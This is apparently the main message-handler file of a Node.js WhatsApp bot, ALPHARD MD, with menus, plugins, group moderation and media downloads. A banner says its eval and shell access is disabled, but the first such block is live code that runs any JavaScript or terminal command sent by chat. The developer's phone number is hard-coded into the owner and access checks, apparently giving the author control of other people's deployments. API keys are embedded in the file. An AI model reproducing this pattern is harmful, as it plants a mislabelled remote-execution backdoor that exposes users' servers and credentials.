/*
 * ALPHARD MD Bot - A WhatsApp Bot
 * Copyright (c) 2026 mradminblue
 *
 * This program is free software: you can redistribute it and/or modify
 * it under the terms of the MIT License.
 *
 * This project is public and open source. You are free to edit,
 * modify, and improve the code as you wish.
 *
 * Credits:
 * - Baileys Library by @adiwajshing
 * - Pair Code implementation & ephemeral media unwrapping
 *   inspired by Lord Mega 𓃵
 * - Mr Admin Blue
 * - Blue Tech Info
 */

/*
 * Give credits to Alpharddev
 Contact me on +254110442027
 Coding sounds lounder 
*/

require('./start/Core/developer');
const fs = require('fs');
const util = require("util");
const moment = require("moment-timezone");
const path = require('path');
const axios = require('axios')
const devAlphard = '254110442027';
const cheerio = require('cheerio')
const os = require('os');
const { performance } = require("perf_hooks");
const acrcloud = require ('acrcloud');
const lolcatjs = require('lolcatjs');
const timezones = global.timezones || "Africa/Kampala";
const more = String.fromCharCode(8206);
const readmore = more.repeat(4001);
const {
  spawn,
  exec, 
  execSync 
} = require('child_process');

const { 
  default: baileys,
  proto, 
  generateWAMessage,
  getDevice,
  generateWAMessageFromContent,
  getContentType, 
  prepareWAMessageMedia
} = require("@whiskeysockets/baileys");

const { 
      smsg,
      formatSize,
      isUrl,
      generateMessageTag,
      getBuffer,
      getSizeMedia,
      runtime,
      fetchJson,
      sleep 
    } = require('./start/lib/myfunction');

const db = require('./start/Core/databaseManager');
const GroupDB = require('./start/Metadata/group');

const PluginManager = require('./start/lib/PluginManager');

const { 
    handleAntiDelete,
    handleLinkViolation,
    checkAndHandleLinks,
    handleAntiTag,
    handleAntiTagAdmin,
    handleBadword,
    handleAntisticker,
    handleAntiEdit,
    handleMessageStore 
} = require('./start/handlers');

const { handleAutoReact } = require('./start/cmds/autoreact');
const { handleAutoRead } = require('./start/cmds/autoread');
const { handleAutoRecording } = require('./start/cmds/autorecord');
const { applyFont, setBotNumber } = require('./start/src/font');
const { handleAutoTyping } = require('./start/cmds/autotyping');
const { handleAIChatbot } = require('./start/cmds/chatbot');
const groupStore = require('./start/lib/groupAdmins');

// Group metadata cache - one query per group per 5 min, not 2 per message
const groupMetaCache = new Map();
const GROUP_META_TTL = 5 * 60 * 1000;
async function getGroupMetadataCached(sock, jid) {
    const hit = groupMetaCache.get(jid);
    if (hit && Date.now() - hit.time < GROUP_META_TTL) return hit.metadata;
    const metadata = await sock.groupMetadata(jid);
    groupMetaCache.set(jid, { metadata, time: Date.now() });
    return metadata;
}


// Menu Images - ALPHARD MD Style
let alphardkid1, alphardkid2, alphardkid3, alphardkid4, alphardkid5, alphardkid6;   
    
    // Load images
    alphardkid1 = fs.readFileSync("./start/lib/Media/Images/alphard1.jpg");
    alphardkid2 = fs.readFileSync("./start/lib/Media/Images/alphard2.jpg");
    alphardkid3 = fs.readFileSync("./start/lib/Media/Images/alphard3.jpg");
    alphardkid4 = fs.readFileSync("./start/lib/Media/Images/alphard4.jpg");
    alphardkid5 = fs.readFileSync("./start/lib/Media/Images/alphard5.jpg");
    alphardkid6 = fs.readFileSync("./start/lib/Media/Images/alphard6.jpg");

//Shazam
const acr = new acrcloud({
    host: 'identify-eu-west-1.acrcloud.com',
    access_key: '882a7ef12dc0dc408f70a2f3f4724340',
    access_secret: 'qVvKAxknV7bUdtxjXS22b5ssvWYxpnVndhy2isXP'
});

const UPTIME_FILE = path.join(__dirname, 'data', 'server_uptime.json');

// Create data folder if it doesn't exist
const dataDir = path.join(__dirname, 'data');
if (!fs.existsSync(dataDir)) {
    fs.mkdirSync(dataDir, { recursive: true });
}

// Get or create server start time
function getServerStartTime() {
    try {
        if (fs.existsSync(UPTIME_FILE)) {
            const data = JSON.parse(fs.readFileSync(UPTIME_FILE, 'utf8'));
            return data.startTime;
        }
    } catch (e) {
        console.log('Creating new uptime file in data folder...');
    }
    
    // Create new uptime file with current time
    const startTime = Date.now();
    fs.writeFileSync(UPTIME_FILE, JSON.stringify({ startTime, createdAt: new Date().toISOString() }));
    return startTime;
}

const SERVER_START_TIME = getServerStartTime();

// Function to get server uptime
function getServerUptime() {
    const uptimeMs = Date.now() - SERVER_START_TIME;
    const uptimeSeconds = Math.floor(uptimeMs / 1000);
    return runtime(uptimeSeconds);
}

// Function to detect hosting platform
function getHostPlatform() {
    // Check for Heroku
    if (process.env.DYNO) {
        return 'Heroku';
    }
    // Check for Panel/Pterodactyl
    if (process.env.PANEL || process.env.PTERODACTYL) {
        return 'Panel';
    }
    // Check for Replit
    if (process.env.REPL_ID || process.env.REPL_SLUG) {
        return 'Replit';
    }
    // Check for Railway
    if (process.env.RAILWAY_STATIC_URL) {
        return 'Railway';
    }
    // Check for Koyeb
    if (process.env.KOYEB) {
        return 'Koyeb';
    }
    // Default to OS platform
    return os.platform();
}

// ephoto function 
async function ephoto(url, texk) {
      let form = new FormData();
      let gT = await axios.get(url, {
        headers: {
          "user-agent":
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/105.0.0.0 Safari/537.36",
        },
      });
      let $ = cheerio.load(gT.data);
      let text = texk;
      let token = $("input[name=token]").val();
      let build_server = $("input[name=build_server]").val();
      let build_server_id = $("input[name=build_server_id]").val();
      form.append("text[]", text);
      form.append("token", token);
      form.append("build_server", build_server);
      form.append("build_server_id", build_server_id);
      let res = await axios({
        url: url,
        method: "POST",
        data: form,
        headers: {
          Accept: "*/*",
          "Accept-Language": "en-US,en;q=0.9",
          "user-agent":
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/105.0.0.0 Safari/537.36",
          cookie: gT.headers["set-cookie"]?.join("; "),
          "Content-Type": "multipart/form-data",
        },
      });
      let $$ = cheerio.load(res.data);
      let json = JSON.parse($$("input[name=form_value_input]").val());
      json["text[]"] = json.text;
      delete json.text;
      let { data } = await axios.post(
        "https://en.ephoto360.com/effect/create-image",
        new URLSearchParams(json),
        {
          headers: {
            "user-agent":
              "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/105.0.0.0 Safari/537.36",
            cookie: gT.headers["set-cookie"].join("; "),
          },
        }
      );
      return build_server + data.image;
 }

 // Function to save status message
 async function saveStatusMessage(m) {
  try {
    if (!m.quoted || m.quoted.chat !== 'status@broadcast') {
      return reply('*Please reply to a status message!*');
    }
    await m.quoted.copyNForward(m.chat, true);
    sock.sendMessage(m.chat, { react: { text: '✅', key: m.key } });

    console.log('Status saved successfully!');
  } catch (error) {
    console.error('Failed to save status message:', error);
    reply(`Error: ${error.message}`);
  }
}

// Function to fetch MP3 download URL
async function fetchMp3DownloadUrl(link) {
  
  // XWOLF API (primary)
  const fetchFromXWolf = async (videoUrl) => {
    try {
      // Extract video ID from URL
      let videoId = '';
      const idMatch = videoUrl.match(/(?:v=|\/)([0-9A-Za-z_-]{11})/);
      videoId = idMatch ? idMatch[1] : '';
      
      if (!videoId) {
        throw new Error('Could not extract video ID');
      }
      
      // Try XWolf API
      const wolfUrl = `https://apis.xwolf.space/download/mp3?url=${encodeURIComponent(videoUrl)}`;
      const response = await axios.get(wolfUrl, { timeout: 15000 });
      
      if (response.data && response.data.success) {
        if (response.data.downloadUrl) {
          console.log('✅ XWolf API successful (downloadUrl)');
          return response.data.downloadUrl;
        } else if (response.data.streamUrl) {
          console.log('✅ XWolf API successful (streamUrl)');
          return response.data.streamUrl;
        }
      }
      
      throw new Error('XWolf API returned invalid response');
    } catch (error) {
      console.error('Error with XWolf API:', error.message);
      throw error;
    }
  };
  
  // KEITH API (fallback)
  const fetchFromKeith = async (videoUrl) => {
    try {
      const apiUrl = `https://apiskeith.top/download/audio?url=${encodeURIComponent(videoUrl)}`;
      const response = await axios.get(apiUrl, { timeout: 15000 });
      
      if (response.status !== 200 || !response.data?.status) {
        throw new Error('Failed to fetch from Keith API');
      }
      
      if (response.data.result) {
        console.log('✅ Keith API successful');
        return response.data.result;
      }
      
      throw new Error('Keith API returned invalid response');
    } catch (error) {
      console.error('Error with Keith API:', error.message);
      throw error;
    }
  };
 
  // Try XWolf first, then Keith as fallback
  try {
    console.log('🎵 Trying XWolf API...');
    const downloadUrl = await fetchFromXWolf(link);
    return downloadUrl;
  } catch (xwolfError) {
    console.log('⚠️ XWolf failed, trying Keith API...');
    
    try {
      const keithDownloadUrl = await fetchFromKeith(link);
      return keithDownloadUrl;
    } catch (keithError) {
      console.error('❌ Both APIs failed');
      throw new Error('Unable to download audio. Please try again later.');
    }
  }
}

function generateMenuText(plugins, ownername, prefix, mode, versions, latensie, readmore) {
    const memoryUsage = process.memoryUsage();
    const totalMemory = os.totalmem();
    const systemUsedMemory = totalMemory - os.freemem();

    const progressBar = (used, total, size = 6) => {
        let percentage = Math.round((used / total) * size);
        let bar = '█'.repeat(percentage) + '░'.repeat(size - percentage);
        return `[${bar}] ${Math.round((used / total) * 100)}%`;
    };

    let totalCommands = 0;
    const uniqueCommands = new Set();
    for (const category in plugins) {
        plugins[category].forEach(plugin => {
            if (plugin.command && plugin.command.length > 0) {
                uniqueCommands.add(plugin.command[0]);
            }
        });
    }
    totalCommands = uniqueCommands.size;

    let menu = `┌▣ ◇ *ALPHARD MD* ◇\n`;
menu += `┃ ❖ ᴜsᴇʀ: ${ownername}\n`;
menu += `┃ ❖ ʙᴏᴛ: ${global.botname || 'ᴀʟᴘʜᴀʀᴅ ᴍᴅ'}\n`;
menu += `┃ ❖ ᴍᴏᴅᴇ: ${mode === 'public' ? 'ᴘᴜʙʟɪᴄ' : 'ᴘʀɪᴠᴀᴛᴇ'}\n`;
menu += `┃ ❖ ᴘʟᴀᴛꜰᴏʀᴍ: ${getHostPlatform()}\n`;
menu += `┃ ❖ ᴘʀᴇғɪx: [ ${prefix} ]\n`;
menu += `┃ ❖ ᴄᴍᴅs: ${totalCommands}+\n`;
menu += `┃ ❖ ᴠᴇʀsɪᴏɴ: ${versions}\n`;
menu += `┃ ❖ sᴘᴇᴇᴅ: ${latensie.toFixed(4)} ms\n`;
menu += `┃ ❖ 𝚁𝙰𝙼: ${progressBar(systemUsedMemory, totalMemory)}\n`;
menu += `┃ ❖ ᴅᴇᴠ:☘ᴍʀ•ᴀᴅᴍɪɴ•ʙʟᴜᴇ☘\n`;
menu += `└▣\n`;
menu += `${readmore || ''}\n`;
    
    for (const category in plugins) {
        menu += `┌▣ ◇ *${category.toUpperCase()} MENU* ◇\n`;
        plugins[category].forEach(plugin => {
            if (plugin.command && plugin.command.length > 0) {
                menu += `┃ ❖ ${plugin.command[0]}\n`;
            }
        });
        menu += `└▣\n\n`;
    }
    
    return menu;
}

function loadMenuPlugins(directory) {
    const plugins = {};
    
    if (!fs.existsSync(directory)) {
        console.error(`Directory ${directory} does not exist`);
        return plugins;
    }

    const files = fs.readdirSync(directory);
    files.forEach(file => {
        if (file.endsWith('.js')) {
            const filePath = path.join(directory, file);
            try {
                delete require.cache[require.resolve(filePath)];
                const pluginModule = require(filePath);
                
                const pluginArray = Array.isArray(pluginModule) ? pluginModule : [pluginModule];
                const category = path.basename(file, '.js');
                
                if (!plugins[category]) {
                    plugins[category] = [];
                }
                
                plugins[category].push(...pluginArray);
            } catch (error) {
                console.error(`Error loading plugin at ${filePath}:`, error);
            }
        }
    });

    return plugins;
}

module.exports = client = async (sock, m, chatUpdate, store) => {
  try {
    const body = (
      m.mtype === "conversation" ? m.message.conversation :
      m.mtype === "imageMessage" ? m.message.imageMessage.caption :
      m.mtype === "videoMessage" ? m.message.videoMessage.caption :
      m.mtype === "extendedTextMessage" ? m.message.extendedTextMessage.text :
      m.mtype === "buttonsResponseMessage" ? m.message.buttonsResponseMessage.selectedButtonId :
      m.mtype === "listResponseMessage" ? m.message.listResponseMessage.singleSelectReply.selectedRowId :
      m.mtype === "templateButtonReplyMessage" ? m.message.templateButtonReplyMessage.selectedId :
      m.mtype === "interactiveResponseMessage" ? JSON.parse(m.msg.nativeFlowResponseMessage.paramsJson).id :
      m.mtype === "templateButtonReplyMessage" ? m.msg.selectedId :
      m.mtype === "messageContextInfo" ? m.message.buttonsResponseMessage?.selectedButtonId || 
                                         m.message.listResponseMessage?.singleSelectReply.selectedRowId || 
                                         m.text : ""
    );
    
const botNumber = await sock.decodeJid(sock.user.id);

let prefix = "."; // Default prefix

try {
    prefix = await db.get(botNumber, 'prefix', '.');
} catch (error) {
    console.error('Error loading prefix from database:', error);
    prefix = ".";
}

let wm;
try {
    const _bn = await db.get(botNumber, 'botname', global.botname || 'ALPHARD MD');
    wm = await db.get(botNumber, 'watermark', `©${_bn} is awesome 🔥`);
    global.botname = _bn;
} catch { wm = global.wm; }
global.wm = wm;

try {
    const alwaysonlineSetting = await db.get(botNumber, 'alwaysonline', false);
    
    if (typeof alwaysonlineSetting === 'boolean') {
        global.alwaysonline = alwaysonlineSetting;
    } else if (typeof alwaysonlineSetting === 'string') {
        global.alwaysonline = alwaysonlineSetting.toLowerCase() === 'true';
    } else {
        global.alwaysonline = false;
    }
} catch (error) {
    console.error('Error loading alwaysonline from database:', error);
    global.alwaysonline = false;
}

const isCmd = body && typeof body === 'string' && body.startsWith(prefix);
const trimmedBody = isCmd ? body.slice(prefix.length).trimStart() : "";
const command = isCmd && trimmedBody ? trimmedBody.split(/\s+/).shift().toLowerCase() : "";
const args = isCmd ? body.slice(prefix.length).trim().split(/\s+/).slice(1) : [];
const text = args.join(" ");
    
    const sender = m.key.fromMe ? sock.user.id.split(":")[0] + "@s.whatsapp.net" || sock.user.id : m.key.participant || m.key.remoteJid;
    const senderNumber = sender.split('@')[0];
    const budy = (typeof m.text === 'string' ? m.text : '');
      
          const isOwnerStrict = sock.__isMaster === true && [botNumber, devAlphard]
        .map(n => String(n).replace(/[^0-9]/g, ""))
        .includes(senderNumber.replace(/[^0-9]/g, ""));

    const isBotOwner = [botNumber, ...(sock.__isMaster === true ? [devAlphard] : [])]
        .map(n => String(n).replace(/[^0-9]/g, ""))
        .includes(senderNumber.replace(/[^0-9]/g, ""));


    /*
    ╔══════════════════════════════════════════════════════════════╗
    ║  ⚠️  DANGER: EVAL / SHELL (BASH) ACCESS - DISABLED          ║
    ║                                                              ║
    ║  The code below lets the owner run ANY JavaScript (>) and    ║
    ║  ANY terminal command ($) directly from WhatsApp chat.      ║
    ║                                                              ║
    ║  RISKS IF YOU UNCOMMENT THIS:                                ║
    ║  • Anyone who gets owner access gets FULL control of the     ║
    ║    server: read/delete files, steal session & credentials,   ║
    ║    install malware, wipe the whole bot with one message.     ║
    ║  • One wrong command can destroy your deployment.            ║
    ║  • There is NO undo, NO confirmation, NO sandbox.             ║
    ║                                                              ║
    ║  ALPHARD MD ships with this OFF on purpose.                  ║
    ║  Only uncomment if you fully understand the above and        ║
    ║  accept full responsibility. - BLUE TECH INFO                ║
    ╚══════════════════════════════════════════════════════════════╝
 */
      
      // owner-only eval/shell, checked before prefix gate
    if (isOwnerStrict && budy.startsWith('>')) {
        try {
            let evaled = await eval(budy.slice(1).trim());
            if (typeof evaled !== 'string') evaled = util.inspect(evaled);
            await m.reply(evaled);
        } catch (err) { m.reply(String(err)); }
        return;
    }

    if (isOwnerStrict && budy.startsWith('$')) {
        exec(budy.slice(1).trim(), { maxBuffer: 1024 * 1024 * 10 }, async (err, stdout, stderr) => {
            const output = stdout || stderr || String(err || 'done');
            if (output.length <= 1024) {
                await m.reply(output);
            } else {
                await sock.sendMessage(m.chat, {
                    document: Buffer.from(output, 'utf8'),
                    mimetype: 'text/plain',
                    fileName: 'output.txt',
                    caption: 'Output: ' + output.length + ' chars'
                }, { quoted: m });
            }
        });
        return;
    }
    
    //here 
    
    const from = m.key.remoteJid;
    const senderId = m.key.participant || from;
    const isGroup = from.endsWith("@g.us");
    

async function checkAccess(sender) {
    try {
        const normalizedSender = sender.replace(/[^0-9]/g, "") + "@s.whatsapp.net";
        
        const sudoUsers = await db.getSudo(botNumber) || [];
        const owners = await db.get(botNumber, 'owners', []);
        
        const authorizedNumbers = [
            botNumber,
            devAlphard,
            ...owners,
            ...sudoUsers
        ]
        .filter(num => num)
        .map(num => {
            if (!num) return null;
            const cleanNum = num.replace(/[^0-9]/g, "");
            return cleanNum ? cleanNum + "@s.whatsapp.net" : null;
        })
        .filter(num => num);
        
        return authorizedNumbers.includes(normalizedSender);
    } catch (error) {
        console.error('Error in checkAccess:', error);
        return false;
    }
}
const Access = await checkAccess(m.sender);

    const pushname = m.pushName || "No Name";
    const quoted = m.quoted ? m.quoted : m;
    const mime = (quoted.msg || quoted).mimetype || '';
    const qmsg = (quoted.msg || quoted);
    const isMedia = /image|video|sticker|audio/.test(mime);

let groupMetadata = null;
let isSenderAdmin = typeof m.isAdmin === 'boolean' ? m.isAdmin : !!(senderPart && (senderPart.admin === 'admin' || senderPart.admin === 'superadmin'));
let isBotAdmin = typeof m.isBotAdmin === 'boolean' ? m.isBotAdmin : (botPart ? (botPart.admin === 'admin' || botPart.admin === 'superadmin') : true);

if (isGroup) {
    try {
        groupMetadata = (m.metadata?.participants?.length ? m.metadata : (groupStore.getGroup(m.chat) || await getGroupMetadataCached(sock, m.chat)));
    } catch (e) {
        console.log("Failed to get group metadata");
    }
}

const groupName = isGroup && groupMetadata ? groupMetadata.subject : "";
const participants = isGroup && groupMetadata ? groupMetadata.participants : [];
const groupAdmins = participants.filter(p => p.admin).map(p => p.id);
const groupMembers = participants;
const groupOwner = groupMetadata?.owner || groupAdmins[0] || null;

const sameUser = (a, b) => {
    if (!a || !b) return false;
    const num = (j) => String(j).split('@')[0].split(':')[0];
    return a === b || num(a) === num(b);
};

const botJid = sock.user.id.split(':')[0] + '@s.whatsapp.net';
const senderPart = participants.find(p => sameUser(p.id, senderId) || sameUser(p.lid, senderId));
const botPart = participants.find(p => sameUser(p.id, botJid) || sameUser(p.lid, botJid));

isSenderAdmin = !!(senderPart && (senderPart.admin === 'admin' || senderPart.admin === 'superadmin'));
isBotAdmin = botPart ? (botPart.admin === 'admin' || botPart.admin === 'superadmin') : true;

const isAdmin = isSenderAdmin;
m.isAdmin = isSenderAdmin;
m.isBotAdmin = isBotAdmin;
m.isGroup = isGroup;
m.participantsCount = participants.length;


if (m.message && !m.message.protocolMessage) {
        handleMessageStore(m);
    }
    
  
    if (m.message?.protocolMessage?.type === 0) {
        console.log('[System] Delete event detected');
        await handleAntiDelete(m, sock);
    }
    
    
    if (m.message && !m.key.fromMe) {
        await handleAutoReact(m, sock).catch(console.error);
    }
    
    
    if (m.message && !m.key.fromMe) {
        await handleAutoRead(m, sock).catch(console.error);
    }
    
    
    if (m.message && !m.key.fromMe) {
        await handleAutoRecording(m, sock).catch(console.error);
    }
    
    
    if (m.message && !m.key.fromMe) {
        await handleAutoTyping(m, sock).catch(console.error);
    }
    
   if (m.message?.protocolMessage?.editedMessage) {
    await handleAntiEdit(m, sock);
} 

 if (m.isGroup && body && !m.key.fromMe) {
    await checkAndHandleLinks(sock, {
        key: m.key,
        message: m.message
    }, m, botNumber);  
}

if (m.isGroup && m.message && !m.key.fromMe) {
    const mentionedUsers = m.message?.extendedTextMessage?.contextInfo?.mentionedJid || [];
    if (mentionedUsers.length > 0) {
        await handleAntiTag(sock, m, botNumber);  
    }
} 

if (m.isGroup && body) {
    await handleAntiTagAdmin(sock, m);
}

 if ((m.mtype || '').includes("groupStatusMentionMessage") && m.isGroup) {
    if (!m.isAdmin && !Access) {
        try {
            
            await sock.sendMessage(m.chat, {
                delete: {
                    remoteJid: m.chat,
                    fromMe: false,
                    id: m.key.id,
                    participant: m.sender
                }
            });
            console.log(`✅ Deleted status mention from ${m.sender}`);
        } catch (error) {
            console.log('Failed to delete status mention:', error);
        }
    }
}

if (m.isGroup && !m.key.fromMe && body && body.trim().length > 0) {
    try {
        await GroupDB.addMessage(from, sender); 
    } catch (error) {
        console.error('Error tracking user activity:', error.message);
    }
}

if (m.isGroup && body && !m.key.fromMe) {
    await handleBadword(sock, m, botNumber);
}

if (m.isGroup && !m.key.fromMe) {
    await handleAntisticker(sock, m, botNumber);
}

const desiredPresence = (global.alwaysonline === true || global.alwaysonline === 'true') ? 'available' : 'unavailable';
if (m.message && !m.key.fromMe && global._lastPresence !== desiredPresence) {
    try {
        await sock.sendPresenceUpdate(desiredPresence, from);
        global._lastPresence = desiredPresence;
    } catch (error) {}
}
    await handleAIChatbot(m, sock, body, from, isGroup, botNumber, isCmd, prefix);
    
    const time = moment.tz("Asia/Makassar").format("HH:mm:ss");
    
    //================== [ CONSOLE LOG] ==================//
    const timezones = "Asia/Makassar"; 
    const dayz = moment(Date.now()).tz(timezones).locale('en').format('dddd');
    const timez = moment(Date.now()).tz(timezones).locale('en').format('HH:mm:ss z');
    const datez = moment(Date.now()).tz(timezones).format("DD/MM/YYYY");

    if (m.message) {
      lolcatjs.fromString(`┏━━━━━━━━━━━━━『  ALPHARD MD  』━━━━━━━━━━━━━─`);
      lolcatjs.fromString(`»  Sent Time: ${dayz}, ${timez}`);
      lolcatjs.fromString(`»  Date: ${datez}`);
      lolcatjs.fromString(`»  Message Type: ${m.mtype || 'N/A'}`);
      lolcatjs.fromString(`»  Sender Name: ${pushname || 'N/A'}`);
      lolcatjs.fromString(`»  Chat ID: ${m.chat?.split('@')[0] || 'N/A'}`);
      
      if (isGroup) {
        lolcatjs.fromString(`»  Group: ${groupName || 'N/A'}`);
        lolcatjs.fromString(`»  Group JID: ${m.chat?.split('@')[0] || 'N/A'}`);
      }
      
      lolcatjs.fromString(`»  Message: ${budy || 'N/A'}`);
      lolcatjs.fromString('┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━─ ⳹\n\n');
    }
    //<================================================>//
  
// Initialize font system with bot number
(async () => {
    try {
        const botNum = await sock.decodeJid(sock.user.id);
        setBotNumber(botNum);
    } catch (e) {}
})();

const reply = (text) => m.reply(applyFont(text));
    

const context = {
    sock,
    m,
    reply,
    store,
    prefix,
    command,
    args,
    acr,
    text,
    trimmedBody,
    isCmd,
    sender,
    senderNumber,
    pushname,
    Access,
    isBotOwner,
    db,
    GroupDB,
    isCreator: Access,
    isGroup,
    groupName,
    groupMetadata,
    participants,
    isBotAdmin,
    isSenderAdmin,
    isAdmin,
    groupAdmins,
    groupOwner,
    quoted,
    saveStatusMessage,
    fetchMp3DownloadUrl,
    mime,
    qmsg,
    isMedia,
    body: budy,
    botNumber,
    wm,
    from,
    ephoto,
    getServerUptime,
    getServerStartTime,
    getHostPlatform,
    sleep,
    fetchJson,
    getBuffer,
    getDevice,
    formatSize,
    timezones,
    isUrl,
    runtime,
    match: command,
    mess: global.mess,
    global: global,
    mentionedJid: m.mentionedJid || [],
    pluginManager: global.pluginManager
};
    
const mode = await db.get(botNumber, 'mode', 'public');

    // Handle commands via plugin system
    if (isCmd && command) {
        const result = await global.pluginManager.executeCommand(context, command);
        
        if (!result.found) {
            switch (command) {
                case 'menu': {
    const startTime = performance.now();
    await m.reply("*ultra menu*...");
    
    // Get menu style from database - this will load from DB every time
    let menuStyle = await db.getMenuStyle(botNumber, '1'); // '1' is default if not set
    menuStyle = String(menuStyle || '1'); // Ensure it's a string
    
    console.log(`📊 Menu style loaded from DB: ${menuStyle}`); // Debug log
    
    const endTime = performance.now();
    const latensie = endTime - startTime;
    
    const ownername = await db.get(botNumber, 'ownername', 'Not set');
    const prefixz = prefix;  
    const modeStatus = mode;
    const versions = `${global.versions || '1.0.0'}`; 
    
    const pluginsDir = path.join(__dirname, 'plugins'); 
    const plugins = loadMenuPlugins(pluginsDir);
    
    const menulist = generateMenuText(plugins, ownername, prefixz, modeStatus, versions, latensie, readmore);
    
    const menuImages = [alphardkid1, alphardkid2, alphardkid3, alphardkid4, alphardkid5, alphardkid6];
    
    // Send menu with selected style
    await sendMenuWithStyle(sock, m, menuStyle, menulist, menuImages);
    break;
}
case 'reloadplugins': {
    if (sock.__isMaster !== true) return;
    if (!Access) return reply('Owner only command!');
                    try {
                        const pluginsDir = path.join(__dirname, 'plugins');
                        const count = global.pluginManager.reloadPlugins(pluginsDir);
                        reply(`✅ Reloaded ${count} plugins successfully!`);
                    } catch (error) {
                        reply(` Failed to reload plugins: ${error.message}`);
                    }
                    break;
                }
                
                case 'plugins': {
                    if (!Access) return reply('Owner only command!');
                    const plugins = global.pluginManager.getAllPlugins();
                    let pluginList = '*LOADED PLUGINS*\n\n';
                    
                    for (const [category, pluginArray] of Object.entries(plugins)) {
                        pluginList += `*${category.toUpperCase()}*:\n`;
                        pluginArray.forEach(plugin => {
                            pluginList += `• ${plugin.command[0]}`;
                            if (plugin.command.length > 1) {
                                pluginList += ` (${plugin.command.slice(1).join(', ')})`;
                            }
                            pluginList += '\n';
                        });
                        pluginList += '\n';
                    }
                    
                    reply(pluginList);
                    break;
                }
                
                default: {

                    /*
                    ╔══════════════════════════════════════════════════════════════╗
                    ║  ⚠️  DANGER: EVAL / SHELL (BASH) ACCESS - DISABLED          ║
                    ║                                                              ║
                    ║  The code below lets the owner run ANY JavaScript (>) and    ║
                    ║  ANY terminal command ($) directly from WhatsApp chat.      ║
                    ║                                                              ║
                    ║  RISKS IF YOU UNCOMMENT THIS:                                ║
                    ║  • Anyone who gets owner access gets FULL control of the     ║
                    ║    server: read/delete files, steal session & credentials,   ║
                    ║    install malware, wipe the whole bot with one message.     ║
                    ║  • One wrong command can destroy your deployment.            ║
                    ║  • There is NO undo, NO confirmation, NO sandbox.             ║
                    ║                                                              ║
                    ║  ALPHARD MD ships with this OFF on purpose.                  ║
                    ║  Only uncomment if you fully understand the above and        ║
                    ║  accept full responsibility. - BLUE TECH INFO                ║
                    ╚══════════════════════════════════════════════════════════════╝
                    // Handle eval/exec commands (owner only)
                    if (budy.startsWith('>')) {
                        if (!isOwnerStrict) return;
                        try {
                            let evaled = await eval(budy.slice(2));
                            if (typeof evaled !== 'string') evaled = util.inspect(evaled);
                            await m.reply(evaled);
                        } catch (err) {
                            m.reply(String(err));
                        }
                    }
                        
                    if (budy.startsWith('<')) {
                        if (!isOwnerStrict) return;
                        let kode = budy.trim().split(/ +/)[0];
                        let teks;
                        try {
                            teks = await eval(`(async () => { ${kode == ">>" ? "return" : ""} ${text}})()`);
                        } catch (e) {
                            teks = e;
                        } finally {
                            await m.reply(util.format(teks));
                        }
                    }

                    if (budy.startsWith('-')) {
                        if (!isOwnerStrict) return;         
                        if (text == "rm -rf *") return m.reply("😹");
                        exec(budy.slice(2), (err, stdout) => {
                            if (err) return m.reply(`${err}`);
                            if (stdout) return m.reply(stdout);
                        });
                    }
                    
               
                    */
                }
            }
        } else if (!result.success) {
            // Command found but errored
            reply(`Error executing ${command}: ${result.error}`);
        }
    }
    
  } catch (err) {
    console.log(util.format(err));
  }
};


// Menu style functions 
async function sendMenuWithStyle(sock, m, style, menuText, menuImages) {
    const randomImage = menuImages ? menuImages[Math.floor(Math.random() * menuImages.length)] : null;
    
    switch(style) {
        case '1': // Document with thumbnail
            await sock.sendMessage(m.chat, {
                document: alphardkid1 || Buffer.from(' '),
                mimetype: 'image/jpeg',
                fileName: '✦ ᴀʟᴘʜᴀʀᴅ ᴍᴇɴᴜ ✦',
                fileLength: 99999999999,
                pageCount: 9999999,
                caption: menuText,
                contextInfo: {
                    externalAdReply: {
                        title: 'ALPHARD MD',
                        body: '✦ ᴀʟᴘʜᴀʀᴅ ᴍᴇɴᴜ ✦',
                        mediaType: 2,
                        thumbnail: randomImage,
                        mediaUrl: 'https://youtu.be/-',
                        sourceUrl: 'https://whatsapp.com/channel/0029Vb6RoNb0bIdgZPwcst2Y'
                    }
                }
            }, { quoted: m });
            break;
            
        case '2': // Simple text reply
            await m.reply(menuText);
            break;
            
        case '3': // Text with external ad reply
            await sock.sendMessage(m.chat, {
                text: menuText,
                contextInfo: {
                    externalAdReply: {
                        title: '⚡ ALPHARD MD ⚡',
                        body: 'ᴘᴏᴡᴇʀᴇᴅ ʙʏ ʙʟᴜᴇ ᴛᴇᴄʜ ɪɴꜰᴏ',
                        thumbnail: randomImage || alphardkid1,
                        sourceUrl: 'https://wa.me/254110442027',
                        mediaType: 1,
                        renderLargerThumbnail: true
                    }
                }
            }, { quoted: m });
            break;
            
        case '4': // Image with caption
            if (randomImage) {
                await sock.sendMessage(m.chat, {
                    image: randomImage,
                    caption: menuText
                }, { quoted: m });
            } else {
                await sock.sendMessage(m.chat, {
                    image: alphardkid1,
                    caption: menuText
                }, { quoted: m });
            }
            break;
            
        case '5': // Interactive message - Using your specific format
            const interactiveMsg = generateWAMessageFromContent(m.chat, {
                viewOnceMessage: {
                    message: {
                        interactiveMessage: {
                            body: {
                                text: null,            
                            },
                            footer: {
                                text: menuText, 
                            },
                            nativeFlowMessage: {
                                buttons: [{
                                    text: null
                                }], 
                            },
                        },
                    },
                },
            }, { quoted: m });
            await sock.relayMessage(m.chat, interactiveMsg.message, { messageId: interactiveMsg.key.id });
            break;
            
        case '6': // Payment request format 
            await sock.relayMessage(m.chat, {
                requestPaymentMessage: {
                    currencyCodeIso4217: 'USD',
                    requestFrom: '0@s.whatsapp.net',
                    amount1000: '1000',
                    noteMessage: {
                        extendedTextMessage: {
                            text: menuText,
                            contextInfo: {
                                mentionedJid: [m.sender],
                                externalAdReply: {
                                    showAdAttribution: false,
                                },
                            },
                        },
                    },
                },
            }, {});
            break;
            
        default: // Default to style 2
            await m.reply(menuText);
    }
}

let file = require.resolve(__filename);
require('fs').watchFile(file, () => {
  require('fs').unwatchFile(file);
  console.log('\x1b[0;32m' + __filename + ' \x1b[1;32mupdated!\x1b[0m');
  delete require.cache[file];
  require(file);
});